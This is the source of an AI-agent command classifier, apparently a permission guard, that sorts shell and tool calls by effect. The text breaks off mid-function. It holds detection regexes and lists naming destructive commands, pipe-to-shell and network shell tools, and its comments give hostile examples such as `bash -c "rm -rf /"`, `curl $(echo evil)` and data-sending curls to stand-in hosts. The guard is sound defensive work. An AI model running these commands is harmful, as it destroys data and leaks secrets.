/**
 * Command classifier — the vibe-check stage.
 *
 * Parses the FULL command string. Never prefix-matches: `rm -rf ${x}` and
 * `curl $(echo evil)` are not the same as `rm -rf build/` or `curl https://x`,
 * so anything containing substitution, variables, or unquoted expansion is
 * treated as one unparseable unit and classified conservatively.
 *
 * @module dsh-vibe-guard/classifier
 */

import { existsSync, lstatSync, readlinkSync } from 'node:fs'
import { dirname, normalize, resolve as pathResolve } from 'node:path'

export type EffectClass =
  | 'read-only'
  | 'workspace-write'
  | 'outside-workspace'
  | 'network'
  | 'destructive'
  | 'secrets'
  | 'exec'
  | 'rule-write'

/** Strictness order. The strictest class in a compound command wins. */
export const CLASS_STRICTNESS: EffectClass[] = [
  'read-only',
  'workspace-write',
  'exec',
  'outside-workspace',
  'network',
  'destructive',
  'rule-write',
  'secrets',
]

/**
 * The tool that writes rules. Its own class is `rule-write`, which can never be
 * auto-allowed: the agent may propose a rule, only a confirmed call writes one.
 * Enforced in Policy.resolve, not by prompt politeness.
 */
export const RULE_TOOL = 'vibe_guard_rule'
/** The rulesheet-edit tool: same rule-write class, never auto-allowed. It replaces
 *  the user's editable rulesheet sections (allow/deny/environment free text). */
export const RULESHEET_TOOL = 'vibe_guard_rulesheet'

export interface ClassifiedCall {
  /** The tool the call came from. */
  tool: string
  /** Strictest class across all subcommands. */
  cls: EffectClass
  /** Normalized command AST fingerprint — the scope of an "always allow". */
  fingerprint: string
  /** The normalized command AST without tool, paths and hosts — what a rule action is matched against. */
  commandPart: string
  /** Subcommands the parser split the string into (one unit if unparseable). */
  parts: string[]
  /** Paths the call touches, resolved absolute. */
  paths: string[]
  /** Hosts the call contacts. */
  hosts: string[]
  /** True when every resolved path stays inside the workspace root. */
  insideWorkspace: boolean
  /** True when the parser could not safely split the command. */
  opaque: boolean
  /** Human-readable one-line summary of what the command does. */
  summary: string
}

const DANGER_TEXT = /\brm\s+(-\w+\s+)*-\w*[rf]|rmtree|os\.(remove|unlink|rmdir)|unlink\(|\bdd\s+if=|\bmkfs|git\s+push\b[^|;&]*(--force|\s-f\b)|git\s+reset\s+--hard|git\s+clean\s+-\w*f|git\s+checkout\s+(--\s+)?\.(\s|$)|git\s+branch\s+-D|\bDROP\s+(TABLE|DATABASE|SCHEMA)|\bTRUNCATE\b|\bDELETE\s+FROM\b(?![^;]*\bWHERE\b)|\b(chmod|chown)\s+-R|\bkill\s+-9|\bpkill\b|\bkillall\b|dropdb|docker\s+(system\s+prune|volume\s+(rm|prune)|rm\s+-f)|systemctl\s+(stop|disable|mask)|\b(shutdown|reboot)\b|\|\s*(sudo\s+)?(ba|z)?sh\b|\bsudo\b/i
/** Commands that print file contents into the model's context. */
const DISPLAY = new Set(['cat', 'head', 'tail', 'less', 'more', 'grep', 'rg', 'egrep', 'fgrep', 'sed', 'awk', 'cut', 'nl', 'tac', 'od', 'xxd', 'hexdump', 'strings', 'base64', 'sort', 'uniq', 'tr', 'column', 'jq', 'diff', 'cmp', 'comm', 'paste', 'join'])
/** A `.env` may be used and piped, not displayed: values masked, only counted/tested, or fed into another program. */
function dotenvUsable(cmd: string, part: string, command: string): boolean {
  if (!DISPLAY.has(cmd)) return true // source, docker --env-file, ls, cp, test, node --env-file, ...
  if (/\s-\w*[qc]\w*(\s|$)/.test(part) && (cmd === 'grep' || cmd === 'rg')) return true // existence / count only
  if (/(cut\s+-d\s*=?\s*['"]?=?['"]?\s*-f\s*1|sed\s+(-E\s+|-r\s+)?['"]s(.)[^'"]*=[^'"]*\2=?<?[\w*]*>?\2|awk\s+-F\s*['"]?=['"]?\s+'\{\s*print\s+\$1\s*\}'|\|\s*wc\b)/.test(command)) return true
  // Piped into a consumer, not printed. `tee` is NOT a consumer: it writes the
  // values to a file, so `cat .env | tee /tmp/x` is read-secrets + write-anywhere
  // (BUG-62). `xargs` stays: it feeds values into another program, and whatever
  // that program does is classified on its own terms.
  return /\.env\S*\s*\|\s*(xargs|docker|podman|psql|mysql|env|sh|bash|source|kubectl|gh|vercel|fly|heroku)\b/.test(command)
}

const SYSTEM_DIR = /^\/(etc|usr|boot|bin|sbin|lib|lib64|var\/lib|sys|proc|root)(\/|$)/
const DOCKER_DESTRUCTIVE = /^\s*(sudo\s+)?docker\s+(system\s+prune|volume\s+(rm|prune)|rm\s+-\w*f|image\s+prune|container\s+prune|network\s+prune)/
const PATTERN_CMDS = new Set(['grep', 'egrep', 'fgrep', 'rg', 'ag', 'awk', 'sed', 'jq'])
const DATA_FLAG = /^(-d|--data(-raw|-binary|-urlencode)?|-H|--header|-X|--request|-m|--max-time|-A|--user-agent|-w|-e|--regexp)$/

/** Commands whose sole effect is reading. */
const READ_ONLY = new Set([
  'ls', 'cat', 'grep', 'rg', 'head', 'tail', 'wc', 'pwd', 'whoami', 'id',
  'env', 'echo', 'printf', 'find', 'tree', 'du', 'df', 'jq', 'sort', 'uniq',
  'cut', 'tr', 'file', 'stat', 'which', 'type', 'date', 'uname', 'uptime',
  'ps', 'top', 'lsof', 'realpath', 'basename', 'dirname', 'seq', 'yes',
  'xxd', 'hexdump', 'od', 'base64', 'md5sum', 'sha1sum', 'sha256sum',
  'less', 'more', 'zcat', 'gunzip', 'tar', 'unzip', 'strings', 'column',
  'awk', 'sed', 'bc', 'node', 'python', 'python3', 'deno', 'bun',
  'diff', 'cmp', 'comm', 'nl', 'tac', 'rev', 'paste', 'join',
  // shell no-ops: `cd` only moves where later relative paths resolve (tracked per command below)
  'cd', 'pushd', 'popd', 'true', 'false', 'test', '[', 'sleep', 'hostname', 'export', 'wait', 'history',
])

/** Shell grammar words that precede or close a command: `do rm x` is the command `rm x`. */
const LEAD = new Set(['do', 'then', 'else', 'elif', 'if', 'while', 'until', '!', '{', '(', 'time'])
const CLOSERS = new Set(['done', 'fi', 'esac', '}', ')', ';;', 'for', 'case', 'in'])
function commandWords(part: string): string[] {
  const w = words(part)
  while (w.length && (LEAD.has(w[0]) || /^[A-Za-z_]\w*=[^$`]*$/.test(w[0]))) w.shift()
  return w.length && CLOSERS.has(w[0]) && w[0] !== 'for' && w[0] !== 'case' ? [] : w
}

/** Write commands that are safe when every target is inside the workspace. */
const WRITE_COMMANDS = new Set([
  'write', 'edit', 'touch', 'mkdir', 'cp', 'mv', 'tee', 'ln', 'install',
  'rsync', 'unzip', 'tar', 'git',
])

/** Always destructive regardless of target. */
const DESTRUCTIVE = new Set([
  'rm', 'rmdir', 'unlink', 'shred', 'truncate', 'dd', 'mkfs', 'fdisk',
  'parted', 'wipefs', 'mkswap', 'shutdown', 'reboot', 'halt', 'poweroff',
  'kill', 'pkill', 'killall', 'chmod', 'chown', 'chgrp', 'chattr',
  'sudo', 'su', 'doas', 'pkexec', 'systemctl', 'service', 'launchctl',
  'mount', 'umount', 'crontab', 'at',
])

/** Network-capable commands. */
const NETWORK = new Set([
  'curl', 'wget', 'nc', 'ncat', 'socat', 'ssh', 'scp', 'sftp', 'rsync',
  'ping', 'dig', 'nslookup', 'traceroute', 'host', 'whois',
  'pip', 'pip3', 'npm', 'pnpm', 'yarn', 'npx', 'uv', 'poetry', 'cargo',
  'go', 'apt', 'apt-get', 'dnf', 'pacman', 'brew', 'docker', 'podman',
  'gh', 'git', 'aws', 'gcloud', 'curlie', 'httpie', 'http',
])

/** Interpreters that can do anything, so they are never auto-allowed. */
const INTERPRETERS = new Set(['node', 'python', 'python3', 'deno', 'bun', 'sh', 'bash', 'zsh', 'perl', 'ruby'])

/**
 * A package manager only touches the network when it resolves or publishes a package.
 * `npm test` is a local runner — classing every npm call as network is what made the
 * plugin feel hostile. Only these subcommands reach the registry.
 */
const PACKAGE_MANAGERS = new Set(['pip', 'pip3', 'npm', 'pnpm', 'yarn', 'npx', 'uv', 'poetry', 'cargo', 'go'])
const RESOLVES_PACKAGES = new Set([
  'install', 'i', 'ci', 'add', 'remove', 'uninstall', 'update', 'upgrade', 'fetch',
  'publish', 'search', 'view', 'outdated', 'get', 'download', 'pull',
])

/**
 * Known build/test runners. They execute arbitrary project code, so they are still
 * `exec`, but the command itself is parsed and its effect is bounded by the sandbox —
 * `npm test` should not need a prompt. An unknown binary is not in this set and stays
 * ask, because the classifier cannot tell what it does.
 */
const TOOLCHAIN = new Set([
  'npm', 'pnpm', 'yarn', 'npx', 'make', 'cargo', 'go', 'pytest', 'tsx', 'tsc',
  'eslint', 'prettier', 'ruff', 'black', 'pytest3', 'vite', 'jest',
])

/** Read-only git subcommands. */
const GIT_READ = new Set(['status', 'log', 'diff', 'show', 'blame', 'ls-files', 'remote'])
/** Git subcommands that destroy local state. */
const PRIVILEGE = new Set(['sudo', 'su', 'doas', 'pkexec'])
/** Destructive commands whose operands are words or devices, never "a file inside the workspace". */
const SYSTEM_WIDE = new Set(['shutdown', 'reboot', 'halt', 'poweroff', 'mkfs', 'fdisk', 'parted', 'wipefs', 'mkswap', 'mount', 'umount', 'crontab', 'at'])
/** Commands that act on processes/services, not on paths: their arguments are names, so "inside the workspace" is meaningless. */
const SERVICE = new Set(['kill', 'pkill', 'killall', 'systemctl', 'service', 'launchctl', 'docker', 'podman'])
const SERVICE_READ_SUB = new Set(['status', 'ps', 'images', 'logs', 'list-units', 'list-unit-files', 'show', 'is-active', 'is-enabled', 'inspect', 'version', 'info'])
/** `python -m X` runs a module the parser cannot see; these are the plain dev tools. */
const SAFE_MODULES = new Set(['pytest', 'unittest', 'json.tool', 'compileall', 'py_compile', 'black', 'ruff', 'mypy', 'flake8', 'venv'])
const GIT_DESTRUCTIVE = new Set(['reset', 'clean', 'rebase', 'gc', 'filter-branch'])

/** `$?` is the last exit code: it cannot smuggle a command or a path, so it is not opaque. */
function isExitStatus(command: string, i: number): boolean {
  return command[i + 1] === '?'
}

/**
 * `${PIPESTATUS[n]}` is an exit code, like `$?`. Other variables stay opaque: `echo $API_KEY`
 * would print an environment secret into the agent's context (BUG-31).
 */
function isExitStatus2(command: string, i: number): boolean {
  return /^\$\{PIPESTATUS\[\d+\]\}/.test(command.slice(i))
}

/**
 * True when `command[i]` is escaped by an ODD run of backslashes: `\$` and
 * `` \` `` are literal characters in bash, not expansion (BUG-68). `\\$` —
 * an escaped backslash FOLLOWED by a dollar — is a real expansion and stays
 * opaque, which the odd/even count captures.
 */
function isEscaped(command: string, i: number): boolean {
  let n = 0
  for (let j = i - 1; j >= 0 && command[j] === '\\'; j--) n++
  return n % 2 === 1
}

/**
 * Skip an arithmetic expansion `$((...))`: pure math, no execution, no
 * expansion (BUG-68). Returns the index AFTER the closing `))`, or -1 when
 * the expansion is unterminated. The caller appends the skipped text so the
 * word survives intact for path/operand analysis.
 */
function skipArithmetic(command: string, i: number): number {
  if (command[i] !== '$' || command[i + 1] !== '(' || command[i + 2] !== '(' || isEscaped(command, i)) return -2 // not an arithmetic expansion
  const close = command.indexOf('))', i + 3)
  if (close === -1) return -1
  const body = command.slice(i + 3, close)
  // Bash runs command substitution INSIDE `$((...))` (`echo $(( $(whoami) ))`
  // executes), and `$x` references expand too — anything with a `$` or a
  // backtick inside is not provably inert (BUG-68).
  if (/[$`]/.test(body)) return -2
  return close + 2
}

/**
 * Split a command string into subcommands. Returns one opaque unit when the
 * string contains constructs the parser cannot resolve safely.
 *
 * Heredocs (BUG-66): `<< 'EOF' … EOF` passes its body as literal DATA to the
 * command's stdin, so the body is skipped without being scanned as code — a
 * markdown snippet full of backticks and `$` must not turn `cat >> notes.md`
 * into an unparseable ask. Two exceptions stay opaque: an UNQUOTED delimiter
 * (bash expands `$VAR`/`$(...)` inside the body, so it can run code) and a
 * heredoc feeding an interpreter (`bash << 'EOF'` — the body IS the program).
 */
export function splitCommand(command: string): { parts: string[]; opaque: boolean; ops: string[] } {
  const parts: string[] = []
  // R18: ops[i] is the operator that follows parts[i] (`;` `|` `||` `&&` `&`, newline = `;`).
  const ops: string[] = []
  let openOp = false
  let current = ''
  let quote: string | null = null
  let opaque = false

  for (let i = 0; i < command.length; i++) {
    const ch = command[i]
    if (quote !== null) {
      if (ch === quote) quote = null
      else if (quote === '"' && !isEscaped(command, i)) {
        // `$((...))` inside double quotes is arithmetic, not substitution (BUG-68).
        const arith = skipArithmetic(command, i)
        if (arith !== -2) {
          if (arith === -1) opaque = true // unterminated arithmetic expansion
          else { current += command.slice(i, arith); i = arith - 1; continue }
        } else if ((ch === '$' && !isExitStatus(command, i) && !isExitStatus2(command, i)) || ch === '`') opaque = true
      }
      current += ch
      continue
    }
    if (ch === '"' || ch === "'") { quote = ch; current += ch; continue }
    // A word-leading `#` outside quotes starts a comment: the rest of the line
    // is data, not code (BUG-68). Bash only treats a word-INITIAL `#` as a
    // comment, so `foo#bar` keeps its `#`.
    if (ch === '#' && (i === 0 || /\s/.test(command[i - 1]))) {
      const nl = command.indexOf('\n', i)
      i = nl === -1 ? command.length : nl - 1 // the newline still acts as a separator
      continue
    }
    // Here-string into an interpreter (`bash <<< "curl x"`): the string IS the program (A2).
    if (ch === '<' && command.startsWith('<<<', i) && INTERPRETERS.has(current.trim().split(/\s+/)[0] ?? '')) opaque = true
    // Heredoc introducer: `<<`, `<<-`, with a quoted or bare delimiter.
    if (ch === '<' && command[i + 1] === '<' && command[i + 2] !== '<' && command[i - 1] !== '<') {
      const m = /^<<-?\s*(?:"([^"]*)"|'([^']*)'|([^\s;|&<]+))/.exec(command.slice(i))
      if (m !== null) {
        const delim = m[1] ?? m[2] ?? m[3] ?? ''
        const quoted = m[1] !== undefined || m[2] !== undefined
        const cmdWord = current.trim().split(/\s+/)[0] ?? ''
        if (!quoted || INTERPRETERS.has(cmdWord)) opaque = true
        // Skip the body: from the next newline through the delimiter line.
        const nl = command.indexOf('\n', i + m[0].length)
        if (nl === -1) { i = command.length; continue } // unterminated: nothing readable left
        let lineStart = nl + 1
        let end = -1
        while (lineStart <= command.length) {
          const lineEnd = command.indexOf('\n', lineStart)
          const line = command.slice(lineStart, lineEnd === -1 ? command.length : lineEnd)
          if (line.trim() === delim) { end = lineEnd; break }
          if (lineEnd === -1) break
          lineStart = lineEnd + 1
        }
        // The operator, delimiter and body are dropped from the part; the part
        // ends where the heredoc ended (its effect is the command + redirects).
        // `end - 1` leaves the delimiter's trailing newline to the separator
        // branch, so a command after the heredoc starts its own part.
        i = end === -1 ? command.length : end - 1
        continue
      }
    }
    // `$((...))` is pure arithmetic — no execution, no expansion (BUG-68).
    const arith = skipArithmetic(command, i)
    if (arith !== -2) {
      if (arith === -1) { opaque = true; current += ch; continue } // unterminated
      current += command.slice(i, arith)
      i = arith - 1
      continue
    }
    // `\$` and `` \` `` are literal characters; an odd backslash run is what
    // makes them literal (BUG-68). `\\$` — escaped backslash, real expansion —
    // still sets opaque.
    if (!isEscaped(command, i) && ((ch === '$' && !isExitStatus(command, i) && !isExitStatus2(command, i)) || ch === '`')) { opaque = true; current += ch; continue }
    // `<(cmd)` / `>(cmd)` run a command the parser cannot see into (A2).
    if ((ch === '<' || ch === '>') && command[i + 1] === '(' && !isEscaped(command, i)) { opaque = true; current += ch; continue }
    if (ch === '\n' || ch === ';' || ch === '|' || ch === '&') {
      const next = command[i + 1] ?? ''
      const prev = command[i - 1] ?? ''
      // `2>&1` and `>&2` are descriptor dupes, not backgrounding separators: the `&`
      // sits between `>` and a number, so splitting here would turn a redirect into a
      // second "subcommand" whose first word is `>1` — an unknown binary → ask.
      if (ch === '&' && (prev === '>' || next === '>')) { current += ch; continue }
      if (current.trim() !== '') { parts.push(current.trim()); ops.push(ch === '\n' ? ';' : ch); openOp = true }
      else if (openOp && ch !== '\n') ops[ops.length - 1] += ch // `&&`, `||`
      current = ''
      continue
    }
    current += ch
  }
  if (current.trim() !== '') parts.push(current.trim())
  if (quote !== null) opaque = true // an unterminated quote: the parser cannot read the rest
  if (parts.length === 0) {
    if (command.trim() === '') return { parts: [command], opaque: true, ops }
    // A command that is only comments and whitespace does nothing, and that is
    // provable — not an unparseable unit (BUG-68).
    if (/^\s*(?:#[^\n]*\n?)+\s*$/.test(command)) return { parts: [], opaque: false, ops }
    return { parts: [command.trim()], opaque: true, ops }
  }
  return { parts, opaque, ops }
}

/** Resolve a relative argument against the workspace root, normalizing `..` segments. */
function resolveRelative(raw: string, workspaceRoot: string): string {
  if (raw.startsWith('/') || raw.startsWith('~')) return raw
  return pathResolve(workspaceRoot, raw)
}

/** Shell-ish word split that respects single and double quotes. Exported: the
 *  fetch-only check in policy.ts needs the same quote-aware argv view. */
export function words(part: string): string[] {
  const out: string[] = []
  const re = /"([^"]*)"|'([^']*)'|(\S+)/g
  let m: RegExpExecArray | null
  while ((m = re.exec(part)) !== null) out.push(m[1] ?? m[2] ?? m[3])
  return out
}

/**
 * Standard sinks and descriptor dupes are not file writes. `grep x 2>/dev/null`
 * and `cmd > /dev/null 2>&1` must stay read-only: the sink is the kernel's null
 * device, not a path the agent writes to, and `>&1` duplicates a descriptor
 * rather than opening anything (BUG-28).
 */
const STANDARD_SINKS = new Set([
  '/dev/null', '/dev/stdin', '/dev/stdout', '/dev/stderr', '/dev/tty',
  '/dev/fd/0', '/dev/fd/1', '/dev/fd/2',
])

function isStandardSink(target: string): boolean {
  if (/^&\d+$/.test(target)) return true // `>&1`, `2>&1`
  const t = target.startsWith('file:') ? target.slice(5) : target
  return STANDARD_SINKS.has(t)
}

/** A shell redirect token (`2>/dev/null`, `>out.txt`, `>&1`, `&>out.txt`), not a command argument. */
function isRedirectToken(word: string): boolean {
  return /^[0-9]*&?[<>]/.test(word) || /^&\d+$/.test(word)
}

/**
 * Redirect targets (`2>/dev/null`, `> path`, `>> path`, `&> path`) are write
 * targets, relative or absolute. Bash needs no whitespace before the operator —
 * `echo x>/etc/cron.d/y` writes /etc/cron.d/y — so the operator is matched
 * ANYWHERE in the part (BUG-58), with quoted spans masked first so a `>` inside
 * quotes is not read as one. The target itself may still be quoted.
 */
function redirectTargets(part: string): string[] {
  // Mask only the CONTENTS of quoted spans, keeping the quote characters: a `>`
  // inside quotes must not read as a redirect, but `>"/etc/x"` IS a redirect to
  // /etc/x and the quote chars are what the target regex below needs to match.
  // (Blanking the whole span, quotes included, erased the operator's neighbour
  // and lost the target entirely — BUG-58 quoted case.)
  const masked = part.replace(/"([^"]*)"|'([^']*)'/g, (m, d, s) => {
    const inner = d ?? s ?? ''
    return (m[0] ?? '') + ' '.repeat(inner.length) + (m[m.length - 1] ?? '')
  })
  const out: string[] = []
  const re = /[0-9]*&?>{1,2}\s*/g
  let m: RegExpExecArray | null
  while ((m = re.exec(masked)) !== null) {
    const after = part.slice(m.index + m[0].length)
    const quoted = /^"([^"]*)"/.exec(after) ?? /^'([^']*)'/.exec(after)
    if (quoted !== null) {
      out.push(quoted[1])
      re.lastIndex = m.index + m[0].length + quoted[0].length
      continue
    }
    const bare = /^[^\s;]+/.exec(after)
    if (bare !== null) out.push(bare[0])
  }
  return out.filter((t) => t !== '' && !isStandardSink(t))
}

/**
 * In-place writers: `sed -i`, `awk -i inplace`, `perl -i` rewrite the file they
 * "read", so a part containing them is a write, not a read.
 */
function inPlaceWrite(part: string): boolean {
  const argv = words(part)
  if (!['sed', 'awk', 'perl', 'ruby'].includes(argv[0] ?? '')) return false
  return argv.some((a) => a === '-i' || a === '--in-place' || a.startsWith('-i:') || a === '-i inplace')
}

/**
 * BUG-79: a plain `gunzip file.gz` is NOT a read — it deletes the archive and
 * writes the extracted file. Only `gunzip -c` / `--stdout` (stdout, source
 * kept) stays read-only, like `zcat`, which only ever prints.
 */
function decompressWrite(part: string): boolean {
  const argv = words(part)
  if (argv[0] !== 'gunzip') return false
  return !argv.slice(1).some((a) => a === '-c' || a === '--stdout')
}

/**
 * Hosts named in URLs or as bare host arguments. Bare hosts (a Tailscale name,
 * `pi`, `backuphost`) have no TLD, so they must be captured too — otherwise a
 * grant for `ssh pi` can never be keyed on a host and the network tier is
 * skipped entirely.
 */
function hostsIn(part: string): string[] {
  const out: string[] = []
  for (const m of part.matchAll(/(?:https?|ssh|git):\/\/(?:[^/@\s]+@)?([^/\s:?#]+)/g)) out.push(normalizeHost(m[1]))
  const argv = words(part)
  const cmd = argv[0] ?? ''
  // BUG-76: the REMOTE side of a transfer is a `host:path` scp-style spec, not
  // the first word that looks like a host. The old scan took the first
  // non-flag argument, so `scp file.txt pi:/x` keyed on `file.txt` (the real
  // host was never allowlistable) and rsync/git scp-URLs were missed entirely.
  // `scp`/`rsync` accept `[user@]host:path`; `git` only `user@host:path` (a
  // bare `host:path` is a local path to git). A Windows drive (`C:\...`) is
  // not a host.
  if (cmd === 'scp' || cmd === 'rsync' || cmd === 'git') {
    const spec = cmd === 'git' ? /^[^@\s/]+@([^:/\s]+):/ : /^(?:[^@\s/]+@)?([^:/\s]+):/
    for (const a of argv.slice(1)) {
      if (a.startsWith('-') || /^[A-Za-z]:[\\/]/.test(a)) continue
      const host = spec.exec(a)?.[1]
      if (host === undefined || host.length < 2 || /^\d+$/.test(host)) continue
      if (/^[a-z0-9][a-z0-9._-]*$/i.test(host) && host !== 'localhost') {
        out.push(normalizeHost(host))
        break
      }
    }
  }
  // ssh/sftp/mosh take the host as a bare argument (`ssh pi`, `sftp user@host`);
  // they have no path operands, so a bare-word scan is correct for them.
  if (['ssh', 'sftp', 'nc', 'ncat', 'ping', 'dig', 'nslookup', 'mosh'].includes(cmd)) {
    for (const a of argv.slice(1)) {
      if (a.startsWith('-')) continue
      // `-p 2222`, `-i key`, `user@host`, `[host]`, `host:path`
      const host = a.replace(/^[\[\]]+$/, '').split('@').pop()?.split(':')[0]?.split('/')[0]
      if (host === undefined || /^\d+$/.test(host)) continue // a port, not a host
      if (/^[a-z0-9][a-z0-9._-]*$/i.test(host) && host !== 'localhost') {
        out.push(normalizeHost(host))
        break
      }
    }
  }
  // R1: URL-ish operands WITHOUT a scheme (`curl evil.com`, `curl -d @f 1.2.3.4:80/x`, `git push evil.com main`).
  if (['curl', 'wget', 'http', 'https', 'httpie', 'curlie'].includes(cmd)) {
    const valueFlags = cmd === 'wget' ? WGET_VALUE_FLAGS : CURL_VALUE_FLAGS
    const args = argv.slice(1)
    for (let i = 0; i < args.length; i++) {
      const a = args[i]
      if (a.startsWith('--')) { const eq = a.indexOf('='); if (eq !== -1 && /^--(url|proxy|connect-to|resolve)$/.test(a.slice(0, eq))) pushBare(a.slice(eq + 1), out); continue }
      if (a.startsWith('-') && a.length > 1) { if (a.length === 2 && valueFlags.includes(a[1])) i++; continue }
      pushBare(a, out)
    }
    // A fetch tool whose target could not be read as a host (`curl intranet`) is still a network call to an unknown host: never "no host, so nothing to check".
    if (out.length === 0 && !/(localhost|127\.0\.0\.1|\[::1\]|0\.0\.0\.0)/.test(part) && !args.every((a) => a.startsWith('-'))) out.push(UNRESOLVED_HOST)
  }
  if (cmd === 'git') {
    const sub = argv[1] ?? ''
    const pos = argv.slice(2).filter((a) => !a.startsWith('-'))
    const remote = sub === 'remote' ? (pos[0] === 'add' || pos[0] === 'set-url' ? pos[2] : undefined) : ['push', 'pull', 'fetch', 'clone', 'ls-remote'].includes(sub) ? pos[0] : undefined
    if (remote !== undefined) pushBare(remote, out)
  }
  return [...new Set(out)].filter((h) => !/^(localhost|127\.0\.0\.1|\[?::1\]?)$/.test(h)) // loopback is a local service, not the network
}

/** Placeholder host for a fetch whose target is not a readable host: unlisted by construction, so it never rides an allowlist. */
export const UNRESOLVED_HOST = '(unresolved-host)'
const CURL_VALUE_FLAGS = 'AbcdeFHKmoTuwxXyYzECrPUQ'
const WGET_VALUE_FLAGS = 'OPiebUTtwlQoaDIAXBgnCkNQ'
// `[user[:pw]@]host[:port][/path]` where host is dotted letters/digits or an IPv4 address.
const BARE_HOST = /^(?:[^@/\s]+@)?((?:[a-z0-9-]+\.)+[a-z]{2,}|\d{1,3}(?:\.\d{1,3}){3}|\[[0-9a-f:]+\])(?::\d+)?(?:[/?#].*)?$/i
function pushBare(arg: string, out: string[]): void {
  if (/^[a-z][a-z0-9+.-]*:\/\//i.test(arg)) return // a scheme URL: already taken by the URL scan
  const h = BARE_HOST.exec(arg)?.[1]
  if (h !== undefined) out.push(normalizeHost(h))
}

/** Normalize a host to the grant key: lowercase, no port, no path, no trailing dot. */
export function normalizeHost(host: string): string {
  return host.toLowerCase().replace(/:\d+$/, '').replace(/\.$/, '')
}

/**
 * Classify one tool call.
 *
 * @param tool - tool name (`bash`, `write`, `edit`, ...).
 * @param args - parsed tool arguments.
 * @param workspaceRoot - absolute session workspace root.
 * @param resolvePath - absolute-path resolver that rejects symlinked roots.
 */
export function classify(
  tool: string,
  args: unknown,
  workspaceRoot: string,
  resolvePath: (p: string, home?: string) => string,
): ClassifiedCall {
  const a = (args ?? {}) as Record<string, unknown>
  const command = typeof a.command === 'string' ? a.command : ''
  const directPath = typeof a.file_path === 'string' ? a.file_path : ''
  const home = process.env.HOME ?? ''

  if (!command && directPath) {
    // A relative tool path resolves against the workspace root, exactly like a
    // bash argument — otherwise `write reports/a.md` is misread as outside-workspace.
    const p = resolvePath(resolveRelative(directPath, workspaceRoot), home)
    let cls = classifyPath(p, workspaceRoot)
    // Reading outside the workspace is what Workspace Write allows too; secrets stay denied (classifyPath).
    if (tool === 'read' && cls === 'outside-workspace') cls = 'read-only'
    return {
      tool,
      cls,
      fingerprint: `${tool}:${p}`,
      commandPart: tool,
      parts: [`${tool} ${directPath}`],
      paths: [p],
      hosts: [],
      opaque: false,
      insideWorkspace: cls === 'workspace-write',
      summary: `${tool} ${p}`,
    }
  }

  const { parts, opaque: unparseable, ops } = splitCommand(command)
  let opaque = unparseable
  let cls: EffectClass = 'read-only'
  let insideWorkspace = true
  let cwd = workspaceRoot // moved by `cd` within this one command
  const paths: string[] = []
  const hosts: string[] = []

  // The rule tools are their own class and can never be auto-allowed.
  if (tool === RULE_TOOL || tool === RULESHEET_TOOL) cls = 'rule-write'

  for (const [pi, part] of parts.entries()) {
    const argv = commandWords(part)
    const cmd = argv[0] ?? ''
    if (!cmd) continue // a bare grammar word (`done`, `fi`)
    if (DOCKER_DESTRUCTIVE.test(part)) { cls = stricter(cls, 'destructive'); insideWorkspace = false }
    if (cmd === 'cd' || cmd === 'pushd') {
      const dest = argv.slice(1).find((a) => !a.startsWith('-'))
      if (dest) cwd = resolvePath(resolveRelative(dest, cwd), home)
    }
    const targets = [...redirectTargets(part)]
    let partPaths = 0
    // Environment dumps hand every API key and token in the process environment to
    // the model (and its provider): a secrets read, whatever the command is called.
    if (dumpsEnvironment(cmd, argv)) cls = 'secrets'
    // A2: forms where a read-only-looking command runs or writes something unseen.
    if (hidesExecution(cmd, argv)) opaque = true
    // bash's /dev/tcp and /dev/udp open sockets from a plain redirect.
    if (/\/dev\/(?:tcp|udp)\//.test(part)) cls = stricter(cls, 'network')

    // A redirect is a write regardless of which command produced it — `echo hi >
    // out.txt` writes out.txt even though echo itself is read-only.
    if (targets.length > 0) cls = stricter(cls, 'workspace-write')

    if (cmd === 'git') {
      const sub = argv[1] ?? ''
      if (GIT_DESTRUCTIVE.has(sub) || argv.includes('--hard') || argv.includes('-fd')) { cls = stricter(cls, 'destructive'); insideWorkspace = false } // uncommitted work is not recoverable
      else if ((sub === 'fetch' || sub === 'pull') && !argv.slice(2).some((a) => /[:@\/]/.test(a) && !a.startsWith('-'))) cls = stricter(cls, 'workspace-write') // a configured remote name, no URL
      else if (sub === 'push' || sub === 'fetch' || sub === 'pull' || sub === 'clone') cls = stricter(cls, 'network')
      else if (sub === 'config' && (argv.includes('--global') || argv.includes('--system'))) cls = stricter(cls, 'outside-workspace')
      else if (!GIT_READ.has(sub)) cls = stricter(cls, 'workspace-write')
    } else if (cmd === 'find' && argv.some((a) => ['-delete', '-exec', '-execdir', '-ok', '-okdir'].includes(a))) {
      cls = stricter(cls, 'destructive') // paths decide inside/outside below
      // A2: the `-exec` payload is a command of its own — classify it too (network, secrets, opaque…)
      // instead of treating every find -exec as one destructive-in-workspace call.
      for (let i = 0; i < argv.length; i++) {
        if (!['-exec', '-execdir', '-ok', '-okdir'].includes(argv[i])) continue
        let end = argv.findIndex((a, j) => j > i && (a === ';' || a === '\\;' || a === '+'))
        if (end === -1) end = argv.length
        const sub = classify(tool, { command: argv.slice(i + 1, end).map((a) => (a === '{}' ? './_found_' : a)).join(' ') }, workspaceRoot, resolvePath)
        cls = stricter(cls, sub.cls)
        hosts.push(...sub.hosts)
        if (sub.opaque) opaque = true
        // `destructive` inside the workspace is auto; a network/secrets/exec payload must not hide behind that.
        if (!['read-only', 'workspace-write', 'destructive'].includes(sub.cls) || !sub.insideWorkspace) insideWorkspace = false
      }
    } else if (DESTRUCTIVE.has(cmd)) {
      cls = stricter(cls, 'destructive')
      if (PRIVILEGE.has(cmd) || SYSTEM_WIDE.has(cmd)) insideWorkspace = false // sudo/su/shutdown act on the system, not on a path (R10: `shutdown now` has a junk operand)
      if (SERVICE.has(cmd) && !(argv.length > 1 && SERVICE_READ_SUB.has(argv.find((a, i) => i > 0 && !a.startsWith('-')) ?? ''))) insideWorkspace = false
    } else if (INTERPRETERS.has(cmd)) {
      // A `-c` / `-e` payload is code this parser cannot see into. The command name is
      // known, but the effect is not, so the call counts as unparseable and stays ask:
      // `bash -c "rm -rf /"` must not auto-pass just because `bash` is a known name.
      if (argv.includes('-c') || argv.includes('-e')) opaque = true
      const mod = argv[argv.indexOf('-m') + 1]
      if (argv.includes('-m') && !SAFE_MODULES.has(mod ?? '')) opaque = true // `python -m http.server` serves the cwd
      // `... | sh` / `... | python`: the interpreter reads its program from stdin, which is unseen code.
      if (pi > 0 && argv.slice(1).filter((a) => !a.startsWith('-')).length === 0) opaque = true
      cls = stricter(cls, 'exec')
    } else if (NETWORK.has(cmd)) {
      if (['npx', 'bunx', 'uvx', 'pipx'].includes(cmd)) {
        const pkg = argv.slice(1).find((a) => !a.startsWith('-')) ?? ''
